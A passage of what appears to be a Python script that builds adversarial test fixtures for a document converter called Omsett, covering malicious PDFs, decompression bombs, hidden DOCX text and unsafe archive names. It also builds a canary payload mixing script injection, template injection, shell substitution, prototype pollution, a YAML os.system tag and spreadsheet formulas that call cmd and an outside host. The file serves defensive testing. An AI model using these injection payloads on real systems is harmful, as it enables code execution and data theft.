    "drafter", node="fails", note=NOT_PACKAGE,
)
script(
    "manifest-of-another-format.drafter",
    package({"format": "something-else"}),
    "A package whose manifest says it is some other kind of file.",
    "drafter", node="fails", note=NOT_PACKAGE,
)
script(
    "holds-prose.drafter",
    package({"main": "cuts.md", "kind": "novel"}),
    "A sound package whose work is prose in Markdown, not a script.",
    "drafter", node="fails", note="This Drafter package holds prose, not a script. Its text is the Markdown file inside it",
)
script(
    "bomb-inside.drafter",
    package(files={"Omsett.fountain": b"INT. ROOM - DAY\n" + b" " * (300 * 1024 * 1024)}),
    "A package whose script is three hundred megabytes of spaces.",
    "drafter", node="fails", note=UNPACKS_TOO_BIG,
)
script(
    "says-it-is-something-else.drafter",
    package(first=("mimetype", b"application/epub+zip")),
    "A ZIP with a .drafter name whose first entry says it is an e-book. It is taken for what "
    "it says it is, an EPUB, and read as one. It is not one: it has no list of what a book holds.",
    "epub", mismatch=True, node="fails", note="This file is not a valid EPUB book",
)
script(
    "package-named.zip",
    DRAFTER_SAMPLE,
    "A sound package with a .zip name. It is converted as the package it is, not unpacked.",
    "drafter", node="succeeds", mismatch=True,
)

# --- PDF ------------------------------------------------------------------------------------------
# A PDF can carry a program to run when it is opened, links that start programs, files attached
# inside it, and a password. Its pages are a tree that can point back at itself, and its
# streams are packed and can unpack to anything. And it can be "tagged" in a way that tells
# nothing, or that covers its pictures and none of its words. Each is converted to HTML.
G = "pdf"
NOT_PDF = "This file is not a valid PDF"
PDF_SAMPLE = sample("pdf/sample.pdf")
PDF_PLAIN = sample("pdf/untagged.pdf")
PDF_FONT = b"<< /F1 << /Type /Font /Subtype /Type1 /BaseFont /Helvetica >> >>"


def pdf_of(objects, trailer=b""):
    """A PDF from numbered objects, with a true table of where each one is."""
    out = bytearray(b"%PDF-1.7\n%\xe2\xe3\xcf\xd3\n")
    offsets = {}
    for number in sorted(objects):
        offsets[number] = len(out)
        out += b"%d 0 obj\n" % number + objects[number] + b"\nendobj\n"
    size = max(objects) + 1
    start = len(out)
    out += b"xref\n0 %d\n0000000000 65535 f \n" % size
    for number in range(1, size):
        out += (b"%010d 00000 n \n" % offsets[number]) if number in offsets else b"0000000000 65535 f \n"
    return bytes(out + b"trailer\n<< /Size %d /Root 1 0 R %s>>\nstartxref\n%d\n%%%%EOF\n" % (size, trailer, start))


def stream_of(data, extra=b""):
    return b"<< /Length %d %s>>\nstream\n" % (len(data), extra) + data + b"\nendstream"


WORDS = b"BT /F1 12 Tf 72 720 Td (An ordinary page of words, long enough to be a paragraph.) Tj ET\n"


def one_page(catalog=b"", page=b"", content=WORDS, more=None, trailer=b""):
    objects = {
        1: b"<< /Type /Catalog /Pages 2 0 R %s>>" % catalog,
        2: b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
        3: b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /Font %s >> /Contents 4 0 R %s>>" % (PDF_FONT, page),
        4: stream_of(content),
    }
    objects.update(more or {})
    return pdf_of(objects, trailer)


def pdf_trap(name, data, why, detect, **more):
    trap(name, data, why, detect, group=G, **more)


pdf_trap(
    "truncated.pdf",
    PDF_SAMPLE[: len(PDF_SAMPLE) // 3],
    "A PDF cut off a third of the way in. The table that says where its parts are is at the "
    "end, and the end is gone.",
    "pdf", node="fails", note=NOT_PDF,
)
pdf_trap(
    "runs-a-script-when-opened.pdf",
    one_page(catalog=b"/OpenAction << /S /JavaScript /JS (app.alert\\('opened'\\); this.submitForm\\('http://elsewhere.example/'\\);) >> /Names << /JavaScript << /Names [(a) << /S /JavaScript /JS (app.alert\\(2\\)) >>] >> >> "),
    "A PDF with a program to run the moment it is opened, and another kept by name. Nothing in "
    "a PDF is run, and neither is carried into the page.",
    "pdf", node="succeeds", absent="app.alert",
)
pdf_trap(
    "links-that-start-programs.pdf",
    one_page(
        page=b"/Annots [5 0 R 6 0 R 7 0 R] ",
        more={
            5: b"<< /Type /Annot /Subtype /Link /Rect [72 716 300 732] /A << /S /Launch /F (C:\\\\Windows\\\\System32\\\\cmd.exe) >> >>",
            6: b"<< /Type /Annot /Subtype /Link /Rect [72 700 300 716] /A << /S /URI /URI (javascript:alert\\(1\\)) >> >>",
            7: b"<< /Type /Annot /Subtype /Link /Rect [72 684 300 700] /A << /S /GoToR /F (\\\\\\\\elsewhere.example\\\\share\\\\x.pdf) >> >>",
        },
    ),
    "Three links: one that starts a program on the computer, one whose address is a script, "
    "and one that opens a file on another machine, which tells that machine who is asking.",
    "pdf", node="succeeds", absent="cmd.exe",
)
pdf_trap(
    "file-attached-inside.pdf",
    one_page(
        catalog=b"/Names << /EmbeddedFiles << /Names [(invoice.exe) 5 0 R] >> >> ",
        more={5: b"<< /Type /Filespec /F (invoice.exe) /EF << /F 6 0 R >> >>", 6: stream_of(b"MZ SECRET-ATTACHMENT")},
    ),
    "A PDF with another file attached inside it, here a program named like an invoice. "
    "Attachments are not read.",
    "pdf", node="succeeds", absent="SECRET-ATTACHMENT",
)
pdf_trap(
    "locked-with-a-password.pdf",
    one_page(trailer=b"/Encrypt << /Filter /Standard /V 1 /R 2 /O <%s> /U <%s> /P -64 >> /ID [<00112233445566778899aabbccddeeff> <00112233445566778899aabbccddeeff>] " % (b"ab" * 32, b"cd" * 32)),
    "A PDF that says it is locked with a password.",
    "pdf", node="fails", note="This PDF is protected by a password, which Omsett cannot open",
)
pdf_trap(
    "pictures-of-pages.pdf",
    one_page(content=b"0.5 g 72 100 468 620 re f\n"),
    "A page that is a picture and no words, as a scan is. There is nothing to read, and the "
    "reason is given.",
    "pdf", node="fails",
    note="This PDF has no text in it. It may be a scan: pictures of pages, which Omsett cannot read the words in yet",
)
pdf_trap(
    "claims-a-billion-pages.pdf",
    pdf_of({
        1: b"<< /Type /Catalog /Pages 2 0 R >>",
        2: b"<< /Type /Pages /Kids [3 0 R] /Count 1000000000 >>",
        3: b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /Font %s >> /Contents 4 0 R >>" % PDF_FONT,
        4: stream_of(WORDS),
    }),
    "One page, in a file that says it has a billion. The figure is not believed: the pages "
    "that are there are counted, and there is one.",
    "pdf", node="succeeds",
)
pdf_trap(
    "pages-inside-themselves.pdf",
    pdf_of({
        1: b"<< /Type /Catalog /Pages 2 0 R >>",
        2: b"<< /Type /Pages /Kids [2 0 R 3 0 R 2 0 R] /Count 3 >>",
        3: b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /Font %s >> /Contents 4 0 R >>" % PDF_FONT,
        4: stream_of(WORDS),
    }),
    "A list of pages that holds itself, twice. A reader that walks the list without noticing "
    "walks it for ever.",
    "pdf", node="fails", note=NOT_PDF,
)
pdf_trap(
    "tagged-for-its-pictures-only.pdf",
    one_page(
        catalog=b"/MarkInfo << /Marked true >> /StructTreeRoot 5 0 R ",
        page=b"/StructParents 0 ",
        content=b"/Figure << /MCID 0 >> BDC\n0.8 g 72 430 120 60 re f 0 g\nEMC\n" + WORDS,
        more={
            5: b"<< /Type /StructTreeRoot /K [6 0 R] /ParentTree 7 0 R >>",
            6: b"<< /Type /StructElem /S /Figure /P 5 0 R /Pg 3 0 R /K [0] /Alt (A chart) >>",
            7: b"<< /Nums [0 [6 0 R]] >>",
        },
    ),
    "A PDF that is tagged, but only for its picture: its words are in no tag. Read by its tags "
    "alone it would come out as the picture's description and nothing else. The tags are not "
    "believed, and the words are read from the page.",
    "pdf", node="succeeds", absent="[Picture: A chart]",
)
deep = {
    1: b"<< /Type /Catalog /Pages 2 0 R /MarkInfo << /Marked true >> /StructTreeRoot 5 0 R >>",
    2: b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
    3: b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /Font %s >> /Contents 4 0 R /StructParents 0 >>" % PDF_FONT,
    4: stream_of(b"/P << /MCID 0 >> BDC\n" + WORDS + b"EMC\n"),
    5: b"<< /Type /StructTreeRoot /K [10 0 R] /ParentTree 6 0 R >>",
    6: b"<< /Nums [0 [5009 0 R]] >>",
}
for i in range(5000):
    deep[10 + i] = b"<< /Type /StructElem /S /%s /P %d 0 R /Pg 3 0 R /K [%s] >>" % (b"P" if i == 4999 else b"Sect", 5 if i == 0 else 9 + i, b"0" if i == 4999 else b"%d 0 R" % (11 + i))
pdf_trap(
    "tags-five-thousand-deep.pdf",
    pdf_of(deep),
    "One paragraph inside five thousand sections, each inside the last. Tags nested past any "
    "that describe a document are not followed, and the words are read from the page.",
    "pdf", node="succeeds",
)
pdf_trap(
    "first-line-only.pdf",
    b"%PDF-1.7\n" + bytes(random.Random(11).randrange(256) for _ in range(4000)),
    "The line a PDF opens with, and four thousand bytes of noise.",
    "pdf", node="fails", note=NOT_PDF,
)
pdf_trap(
    "picture-named.pdf",
    GOOD,
    "A PNG with a .pdf name.",
    "png", node="succeeds", mismatch=True,
)
pdf_trap(
    "report-named.txt",
    PDF_PLAIN,
    "A sound PDF with a .txt name.",
    "pdf", node="succeeds", mismatch=True,
)

# --- code: the same payload, planted in every format ----------------------------------------------
# One adversarial payload, put wherever a format holds text. If any part of it ever ran, in the
# page, in the worker or in Node, it would leave a mark the tests look for after every trap:
#
#   a global named __omsett_canary;   a property on every object (prototype pollution);
#   a file at /tmp/omsett-canary;     a dialog;     a request to another site.
#
# Each of these files is also converted to every format its kind can become
# (fixtures/code-traps.test.ts), and no result may hold a live script.
G = "code"
MARK = "globalThis.__omsett_canary=1"
SHELL = "touch /tmp/omsett-canary"
CANARY = (
    '"><script>%s;alert("omsett-canary");fetch("http://canary.invalid/x")</script>'
    '<img src=x onerror="%s"><svg onload="%s"></svg><iframe src="javascript:%s"></iframe>'
    " ${%s} {{constructor.constructor('%s')()}} <%%= %s %%> #{%s}"
    " $(%s) `%s` ;%s; | %s && %s"
    " javascript:%s //"
) % ((MARK,) * 8 + (SHELL,) * 5 + (MARK,))
CB = CANARY.encode()
XML_CANARY = CANARY.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;").replace('"', "&quot;").encode()


def code(name, data, why, detect, **more):
    trap(name, data, why, detect, group=G, **more)


WHY = "The adversarial payload %s. Nothing in it may run, here or in any format this becomes."
J = json.dumps(CANARY)

code("code.json", ('{"__proto__": {"polluted": true}, "constructor": {"prototype": {"polluted": true}}, "note": %s, %s: "as a name"}\n' % (J, J)).encode(),
     WHY % "as a value and as a name, beside names that mean something to JavaScript", "json", node="succeeds")
code("code.jsonl", ('{"__proto__": {"polluted": true}, "note": %s}\n{"note": "second line"}\n' % J).encode(),
     WHY % "in a line of JSON Lines", "jsonl", node="succeeds")
code("code.yaml", ("note: %s\nrun: !!js/function 'function(){%s}'\nshell: !!python/object/apply:os.system ['%s']\n__proto__:\n  polluted: true\n" % (J, MARK, SHELL)).encode(),
     WHY % "as a value, with two tags that ask the reader to build a function and to run a command", "yaml", node="succeeds")
code("code.toml", ('note = %s\n\n[__proto__]\npolluted = true\n' % J).encode(),
     WHY % "as a value, beside a table named __proto__", "toml", node="succeeds")
code("code.xml", b'<?xml version="1.0"?>\n<?xml-stylesheet href="javascript:' + MARK.encode() + b'"?>\n<notes><note onclick="' + XML_CANARY + b'">' + XML_CANARY + b"</note><script>" + MARK.encode() + b"</script></notes>\n",
     WHY % "as text and as an attribute, with a script tag and a stylesheet that is code", "xml", node="succeeds")
code("names-that-pollute.xml", b"<notes><__proto__><polluted>true</polluted></__proto__><constructor><prototype><polluted>true</polluted></prototype></constructor></notes>\n",
     "Tags named for the parts of JavaScript that every object shares. A reader that builds objects from tag names would change every object there is. The reader refuses the names.", "xml", node="fails", note="This file is not valid XML")
quoted = '"' + CANARY.replace('"', '""') + '"'
code("code.csv", ('name,note,__proto__\n%s,%s,polluted\n"=cmd|\' /C %s\'!A0","=WEBSERVICE(""http://canary.invalid/"")",x\n' % (quoted, quoted, SHELL)).encode(),
     WHY % "in cells, beside two formulas a spreadsheet would run", "csv", node="succeeds")
code("code.tsv", ("name\tnote\n%s\t%s\n" % (CANARY.replace("\t", " "), "second")).encode(),
     WHY % "in a cell", "tsv", node="succeeds")
esc = CANARY.replace("\\", "\\\\").replace(";", "\\;").replace(",", "\\,")
code("code.vcf", ("BEGIN:VCARD\r\nVERSION:3.0\r\nFN:%s\r\nEMAIL:%s\r\nNOTE:%s\r\nEND:VCARD\r\n" % (esc, esc, esc)).encode(),
     WHY % "as a contact's name, address and note", "vcf", node="succeeds")
code("code.ics", ("BEGIN:VCALENDAR\r\nVERSION:2.0\r\nBEGIN:VEVENT\r\nUID:1\r\nDTSTART:20261123T090000Z\r\nSUMMARY:%s\r\nLOCATION:%s\r\nDESCRIPTION:%s\r\nEND:VEVENT\r\nEND:VCALENDAR\r\n" % (esc, esc, esc)).encode(),
     WHY % "as an event's title, place and description", "ics", node="succeeds")
code("code.xlsx", book({"xl/worksheets/sheet2.xml": sheet('<row r="1">' + text_cell("A1", "name") + text_cell("B1", "__proto__") + '</row><row r="2">' + text_cell("A2", XML_CANARY.decode()) + text_cell("B2", "polluted") + '<c r="C2"><f>' + XML_CANARY.decode() + "</f><v>0</v></c></row>")}),
     WHY % "in a cell and in a formula, beside a column named __proto__", "xlsx", node="succeeds")

one_line = CANARY.replace("-->", "- ->")
code("code.srt", ("1\n00:00:01,000 --> 00:00:04,000\n%s\n" % one_line).encode(), WHY % "as a subtitle", "srt", node="succeeds", absent="<script")
code("code.vtt", ("WEBVTT\n\n00:00:01.000 --> 00:00:04.000\n%s\n" % one_line).encode(), WHY % "as a subtitle", "vtt", node="succeeds", absent="<script")
code("code.ass", ASS_HEAD + b"Dialogue: 0,0:00:01.00,0:00:04.00,Default,,0,0,0,," + one_line.encode() + b"\n", WHY % "as a line of dialogue", "ass", node="succeeds", absent="<script")
code("code.ssa", SSA_HEAD + b"Dialogue: Marked=0,0:00:01.00,0:00:04.00,Default,,0,0,0,," + one_line.encode() + b"\n", WHY % "as a line of dialogue", "ssa", node="succeeds", absent="<script")
code("code.sbv", ("0:00:01.000,0:00:04.000\n%s\n" % one_line).encode(), WHY % "as a caption", "sbv", node="succeeds", absent="<script")
code("code.lrc", ("[00:01.00]%s\n[00:04.00]\n" % one_line).encode(), WHY % "as a line of lyrics", "lrc", node="succeeds", absent="<script")
TTML_HEAD = b'<?xml version="1.0" encoding="UTF-8"?>\n<tt xmlns="http://www.w3.org/ns/ttml">\n<body><div>\n'
code("code.ttml", TTML_HEAD + b'<p begin="1s" end="4s" onclick="' + XML_CANARY + b'">' + XML_CANARY + b"</p>\n</div></body>\n</tt>\n", WHY % "as a subtitle and as an attribute", "ttml", node="succeeds", absent="<script")
code("code.smi", b"<SAMI>\n<BODY>\n<SYNC Start=1000><P Class=ENCC>" + CB + b"\n<SYNC Start=4000><P Class=ENCC>&nbsp;\n</BODY>\n</SAMI>\n", WHY % "as a caption, in a format written like a web page", "smi", node="succeeds", absent="<script")
code("code.sub", ("{25}{100}%s\n" % one_line.replace("|", "/")).encode(), WHY % "as a subtitle", "microdvd", node="succeeds", absent="<script")

code("code.md", ("# %s\n\n%s\n\n[a link](javascript:%s) ![a picture](javascript:%s)\n\n```\n%s\n```\n" % (CANARY, CANARY, MARK, MARK, CANARY)).encode(),
     WHY % "as a heading, a paragraph, a link, a picture and a block of code", "md", node="succeeds", absent="<script")
code("code.html", b"<!doctype html>\n<html><head><title>" + CB + b"</title><script>" + MARK.encode() + b"</script></head><body onload=\"" + MARK.encode() + b"\"><h1>Title</h1><p>" + CB + b'</p><a href="javascript:' + MARK.encode() + b'">link</a><p>' + XML_CANARY + b"</p></body></html>\n",
     WHY % "as markup that is live, and again as text", "html", node="succeeds", absent="<script>" + MARK)
code("code.docx", doc({"word/document.xml": body_of(words(XML_CANARY.decode()) + '<w:p><w:hyperlink r:id="rId4"><w:r><w:t>a link</w:t></w:r></w:hyperlink></w:p>'),
                       "word/_rels/document.xml.rels": RELS.replace(b"https://omsett.com", b"javascript:" + MARK.encode())}),
     WHY % "as a paragraph, with a link whose address is a script", "docx", node="succeeds", absent="<script>" + MARK)
code("code.pptx", deck({"ppt/slides/slide1.xml": FIRST.replace(b"Omsett", XML_CANARY, 1),
                        "ppt/slides/_rels/slide2.xml.rels": DECK["ppt/slides/_rels/slide2.xml.rels"].replace(b"https://omsett.com", b"javascript:" + MARK.encode())}),
     WHY % "as a slide's title, with a link whose address is a script", "pptx", node="succeeds", absent="<script>" + MARK)
pdf_text = CANARY.replace("\\", "\\\\").replace("(", "\\(").replace(")", "\\)").encode("latin-1")
code("code.pdf", one_page(catalog=b"/OpenAction << /S /JavaScript /JS (" + MARK.encode() + b") >> ", content=b"BT /F1 9 Tf 20 720 Td (" + pdf_text + b") Tj ET\n" + WORDS.replace(b"720", b"700")),
     WHY % "as words on the page, with a program to run on opening", "pdf", node="succeeds", absent="<script>" + MARK)

code("code.fountain", ("Title: %s\n\nINT. ROOM - DAY\n\n%s\n\nADA\n%s\n" % (one_line, CANARY, one_line)).encode(), WHY % "as the title, a line of action and a line of dialogue", "fountain", node="succeeds")
code("code.fdx", b'<?xml version="1.0"?>\n<FinalDraft><Content><Paragraph Type="Action" onclick="' + XML_CANARY + b'"><Text>' + XML_CANARY + b"</Text></Paragraph><script>" + MARK.encode() + b"</script></Content></FinalDraft>\n",
     WHY % "as a line of action and as an attribute, with a script tag", "fdx", node="succeeds")
code("code.drafter", package({"title": CANARY, "__proto__": {"polluted": True}, "constructor": {"prototype": {"polluted": True}}}, files={"Omsett.fountain": ("INT. ROOM - DAY\n\n%s\n" % CANARY).encode()}),
     WHY % "in the script and in the manifest, beside names that mean something to JavaScript", "drafter", node="succeeds")

svg_code = b'<svg xmlns="http://www.w3.org/2000/svg" width="64" height="40" onload="' + XML_CANARY + b'"><script>' + MARK.encode() + b';alert(1)</script><rect width="64" height="40" fill="#3b6cff"/><text x="2" y="20" font-size="6">' + XML_CANARY + b'</text><a href="javascript:' + MARK.encode() + b'"><rect width="9" height="9"/></a><foreignObject width="9" height="9"><body xmlns="http://www.w3.org/1999/xhtml" onload="' + XML_CANARY + b'"/></foreignObject></svg>\n'
code("code.svg", svg_code, WHY % "as a script, as handlers, as a link, and as text", "svg", node="succeeds", absent="omsett_canary")
JPEG_SAMPLE = sample("jpeg/sample.jpg")
code("code.jpg", JPEG_SAMPLE[:2] + b"\xff\xfe" + struct.pack(">H", len(CB) + 2) + CB + JPEG_SAMPLE[2:],
     WHY % "in the comment a JPEG may carry", "jpeg", node="succeeds", absent="omsett_canary")
GIF_SAMPLE = sample("gif/sample.gif")
code("code.gif", GIF_SAMPLE[:-1] + b"\x21\xfe" + bytes([len(CB[:250])]) + CB[:250] + b"\x00" + GIF_SAMPLE[-1:],
     WHY % "in the comment a GIF may carry", "gif", node="succeeds", absent="omsett_canary")
code("code.ttf", sfnt([(tag, data + CB if tag == b"name" else data) for tag, data in TT]),
     WHY % "in the table that holds a font's name. A font is carried across table by table, so it is still there afterwards, as bytes that nothing reads as code", "ttf", node="succeeds")

# Written with ${IFS} for the space: a folder name that ends in a space is refused for being one.
SHELL_NAME = SHELL.replace(" ", "${IFS}").encode()
names = [b"$(%s).txt" % SHELL_NAME, b"`%s`.txt" % SHELL_NAME, b";%s;.sh" % SHELL_NAME, b"__proto__", b"constructor", b"<img src=x onerror=alert(1)>.html", b"run.sh", b"index.html"]
members = [{"name": n, "data": CB, "mode": 0o100755} for n in names]
code("code.zip", zip_of(members, comment=CB[:200]), WHY % "as the contents of every file, with files named as commands, as markup, and as names that mean something to JavaScript, all marked as programs", "zip", node="succeeds")
code("code.tar", tar_of(*[(tar_header(n[:99], len(CB), mode=0o755), CB) for n in names]), WHY % "as the contents of every file, with files named as commands and marked as programs", "tar", node="succeeds")
code("code.tar.gz", gz(tar_of(*[(tar_header(n[:99], len(CB), mode=0o755), CB) for n in names])), WHY % "the same, squeezed", "tgz", node="succeeds")


# --- Found by the audit of 23 November 2026 ------------------------------------------------------
# Each of these got through, or cost far more than its size, until that audit. They are filed
# with the traps of their own kind.

HIDING_STYLES = ('<?xml version="1.0"?><w:styles %s>'
    '<w:style w:type="character" w:styleId="Secret"><w:name w:val="Secret"/><w:rPr><w:vanish/></w:rPr></w:style>'
    '<w:style w:type="character" w:styleId="SecretToo"><w:name w:val="SecretToo"/><w:basedOn w:val="Secret"/></w:style>'
    '<w:style w:type="paragraph" w:styleId="HiddenPara"><w:name w:val="HiddenPara"/><w:rPr><w:vanish/></w:rPr></w:style>'
    '</w:styles>' % WNS).encode()
trap(
    "hidden-every-other-way.docx",
    doc({"word/styles.xml": HIDING_STYLES, "word/document.xml": body_of(
        '<w:p><w:r><w:t xml:space="preserve">What the document says. </w:t></w:r><w:r><w:rPr><w:rStyle w:val="Secret"/></w:rPr><w:t>SECRET-BY-STYLE</w:t></w:r>'
        '<w:r><w:rPr><w:rStyle w:val="SecretToo"/></w:rPr><w:t>SECRET-BY-A-STYLE-BASED-ON-IT</w:t></w:r></w:p>'
        '<w:p><w:pPr><w:pStyle w:val="HiddenPara"/></w:pPr><w:r><w:t>SECRET-PARAGRAPH</w:t></w:r></w:p>'
        '<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r><w:r><w:instrText> SET price "9" </w:instrText></w:r><w:r><w:fldChar w:fldCharType="separate"/></w:r>'
        '<w:r><w:t>SECRET-FIELD</w:t></w:r><w:r><w:fldChar w:fldCharType="end"/></w:r><w:r><w:t>And after the field.</w:t></w:r></w:p>'
        '<w:p><w:fldSimple w:instr=" SET other &quot;x&quot; "><w:r><w:t>SECRET-SIMPLE-FIELD</w:t></w:r></w:fldSimple></w:p>'
        '<w:tbl><w:tr><w:tc><w:p><w:r><w:t>A row that is shown</w:t></w:r></w:p></w:tc></w:tr>'
        '<w:tr><w:trPr><w:del w:id="5" w:author="a"/></w:trPr><w:tc><w:p><w:r><w:t>SECRET-DELETED-ROW</w:t></w:r></w:p></w:tc></w:tr>'
        '<w:tr><w:trPr><w:hidden/></w:trPr><w:tc><w:p><w:r><w:t>SECRET-HIDDEN-ROW</w:t></w:r></w:p></w:tc></w:tr></w:tbl>'
    )}),
    "Words hidden in every way but the plain one: by the style they are given, by a style based on that one, by their "
    "paragraph's style, as the stored result of a field that shows nothing, and in table rows deleted or marked hidden. None is carried across.",
    "docx", group="documents", node="succeeds", absent="SECRET-",
)
trap(
    "two-million-empty-paragraphs.docx",
    doc({"word/document.xml": body_of(words("x") + "<w:p/>" * 2_000_000)}),
    "Two million paragraphs with nothing in them: twelve megabytes of tags, 18 KB as a file, and over a gigabyte once read. The tags are counted before any is read.",
    "docx", group="documents", node="fails", note="This document is too large to convert in a browser",
)
FOOTNOTE_OF = lambda inner: ('<w:footnotes %s><w:footnote w:id="1"><w:p>%s</w:p></w:footnote></w:footnotes>' % (WNS, inner)).encode()
trap(
    "a-note-named-ten-thousand-times.docx",
    doc({"word/document.xml": body_of('<w:p><w:r><w:t>Named.</w:t></w:r>' + '<w:r><w:footnoteReference w:id="1"/></w:r>' * 10_000 + "</w:p>")},
        {"word/footnotes.xml": FOOTNOTE_OF('<w:r><w:t>%s</w:t></w:r><w:r><w:footnoteReference w:id="1"/></w:r>' % ("words " * 40_000))}),
    "A footnote of 240 KB, referred to ten thousand times and once by itself. Copied out for each reference it would be over two gigabytes; "
    "it is written once, and every reference points to it.",
    "docx", group="documents", node="succeeds",
)
trap(
    "moved-boxed-and-noted.docx",
    doc({"word/document.xml": body_of(
        '<w:p><w:moveFrom w:id="1"><w:r><w:t>SECRET-WHERE-IT-WAS </w:t></w:r></w:moveFrom><w:moveTo w:id="2"><w:r><w:t>Moved here.</w:t></w:r></w:moveTo></w:p>'
        '<w:p><w:r><w:rPr><w:vanish/></w:rPr><w:drawing><w:txbxContent><w:p><w:r><w:t>SECRET-IN-A-HIDDEN-BOX</w:t></w:r></w:p></w:txbxContent></w:drawing></w:r>'
        '<w:del w:id="3"><w:r><w:footnoteReference w:id="1"/></w:r></w:del><w:r><w:t>Shown.</w:t></w:r></w:p>'
        '<w:p><w:r><w:drawing><wp:anchor xmlns:wp="w"><wp:docPr id="1" name="Box" hidden="1"/><w:txbxContent><w:p><w:r><w:t>SECRET-IN-A-HIDDEN-SHAPE</w:t></w:r></w:p></w:txbxContent></wp:anchor></w:drawing></w:r>'
        '<w:r><w:pict><v:shape xmlns:v="v" style="visibility:hidden"><w:txbxContent><w:p><w:r><w:t>SECRET-IN-AN-INVISIBLE-SHAPE</w:t></w:r></w:p></w:txbxContent></v:shape></w:pict></w:r></w:p>'
    )}, {"word/footnotes.xml": FOOTNOTE_OF('<w:r><w:t>SECRET-NOTE-OF-DELETED-TEXT</w:t></w:r>')}),
    "Text moved with changes tracked, still in the file where it was; a text box in a run marked hidden, one in a shape marked hidden and one in a shape styled invisible; and a footnote whose only "
    "reference was deleted. None of them is what the document says, and none is carried across.",
    "docx", group="documents", node="succeeds", absent="SECRET-",
)
HIDDEN_SHAPE = b'<p:sp><p:nvSpPr><p:cNvPr id="99" name="Hidden" hidden="1"/><p:cNvSpPr/><p:nvPr/></p:nvSpPr><p:txBody><a:bodyPr/><a:p><a:r><a:t>SECRET-HIDDEN-SHAPE</a:t></a:r></a:p></p:txBody></p:sp></p:spTree>'
trap(
    "hidden-spelled-another-way.pptx",
    deck({
        "ppt/slides/slide2.xml": DECK["ppt/slides/slide2.xml"].replace(b"<p:sld ", b'<p:sld show="false" ', 1).replace(b"</p:spTree>", b'<p:sp><p:nvSpPr><p:cNvPr id="98" name="x"/><p:cNvSpPr/><p:nvPr/></p:nvSpPr><p:txBody><a:bodyPr/><a:p><a:r><a:t>SECRET-HIDDEN-SLIDE</a:t></a:r></a:p></p:txBody></p:sp></p:spTree>', 1),
        "ppt/slides/slide1.xml": FIRST.replace(b"</p:spTree>", HIDDEN_SHAPE, 1),
    }),
    'A slide hidden with the word "false" where most files write "0", and a text box hidden in the editor on a slide that is shown. Neither was shown to the audience, and neither is carried across.',
    "pptx", group="slides", node="succeeds", absent="SECRET-",
)
trap(
    "ten-million-empty-rows.xlsx",
    book({"xl/worksheets/sheet2.xml": sheet("<row/>" * 10_000_000 + '<row r="1">' + text_cell("A1", "x") + '</row><row r="2">' + text_cell("A2", "y") + "</row>")}),
    "Ten million rows with nothing in them: sixty megabytes of tags, under 100 KB as a file, and three gigabytes once read. Empty rows are counted like any others, before any is read.",
    "xlsx", group="workbooks", node="fails", note=BOOK_TOO_BIG,
)
trap(
    "tag-left-behind.srt",
    b"1\n00:00:01,000 --> 00:00:02,000\n<<b>img src=x onerror=alert(1)>\n\n2\n00:00:03,000 --> 00:00:04,000\nhello\n\n<{\\x}script>alert(1)<{\\x}/script>\n",
    "A tag written inside another, so that taking the inner one out leaves the outer one whole; and a tag broken up by a position code, after a blank line. Tags are taken out until none is left.",
    "srt", group="subtitles", node="succeeds", absent="<img",
)
trap(
    "tag-spelled-in-entities.vtt",
    b"WEBVTT\n\n00:01.000 --> 00:02.000\n&lt;&lt;b&gt;script&gt;alert(1)&lt;&lt;b&gt;/script&gt;\n",
    "A script tag spelled out in escapes, with another tag inside it: unescaped and stripped once, it is a script tag. It is stripped until it is not.",
    "vtt", group="subtitles", node="succeeds", absent="<script",
)
trap(
    "words-after-eighty-thousand-blank-lines.srt",
    b"1\n00:00:01,000 --> 00:00:02,000\nhi\n\n" + b"x\n\n" * 80_000,
    "One subtitle whose words go on after a blank line eighty thousand times. Each piece is added once, not re-read with all that came before.",
    "srt", group="subtitles", node="succeeds",
)
_big = max(TT, key=lambda t: len(t[1]))
_font = bytearray(sfnt(TT + [(b"zz%02d" % i, _big[1]) for i in range(40)]))
_count = struct.unpack(">H", _font[4:6])[0]
_where = {bytes(_font[12 + 16 * i : 16 + 16 * i]): 12 + 16 * i for i in range(_count)}
_home = _font[_where[_big[0]] + 8 : _where[_big[0]] + 12]
for _tag, _at in _where.items():
    if _tag.startswith(b"zz"):
        _font[_at + 8 : _at + 12] = _home
trap(
    "tables-that-share-their-bytes.ttf",
    bytes(_font),
    "A font with forty extra tables that all point at the same bytes as its largest. Read, it is one font; written out with each table given its own copy, it is forty times the size.",
    "ttf", group="fonts", node="fails", note=NOT_FONT % "TTF",
)
ALIKE = "This archive holds two files whose names differ only in capitals or accents. On many computers one would overwrite the other"
UNKEEPABLE = "This archive holds a file with a name Windows cannot keep safely: a device name such as NUL, a name ending in a dot or a space, or one with a colon in it"
trap("names-differ-only-in-capitals.zip", zip_of([{"name": b"Readme.txt", "data": b"the one that is checked\n"}, {"name": b"README.TXT", "data": b"the one that is kept\n"}]),
     "Two files whose names differ only in capitals. On a Windows or Mac disk they are one file, and the second replaces the first.", "zip", group="archives", node="fails", note=ALIKE)
trap("names-differ-only-in-accents.zip", zip_of([{"name": "café.txt".encode(), "data": b"one\n"}, {"name": "café.txt".encode(), "data": b"two\n"}]),
     "Two files with one name, its accent written two ways. They look the same and, on a Mac, are the same.", "zip", group="archives", node="fails", note=ALIKE)
trap("named-for-a-device.zip", zip_of([{"name": b"notes.txt", "data": b"x\n"}, {"name": b"NUL.txt", "data": b"x\n"}]),
     "A file named NUL.txt. On Windows that is not a file but the device that swallows whatever is written to it.", "zip", group="archives", node="fails", note=UNKEEPABLE)
trap("a-second-stream.tar", tar_of((tar_header(b"notes.txt:hidden.exe", 2), b"x\n")),
     "A name with a colon in it. On Windows this writes a hidden second stream of notes.txt, which no folder listing shows.", "tar", group="archives", node="fails", note=UNKEEPABLE)
trap("a-file-that-is-also-a-folder.zip", zip_of([{"name": b"dir", "data": b"x\n"}, {"name": b"dir/inside.txt", "data": b"x\n"}]),
     "A file called dir, and a file inside a folder called dir. It cannot be both.", "zip", group="archives", node="fails", note="This file is not a valid ZIP archive")
_pax = b"0" * 80_000 + b"3 x"
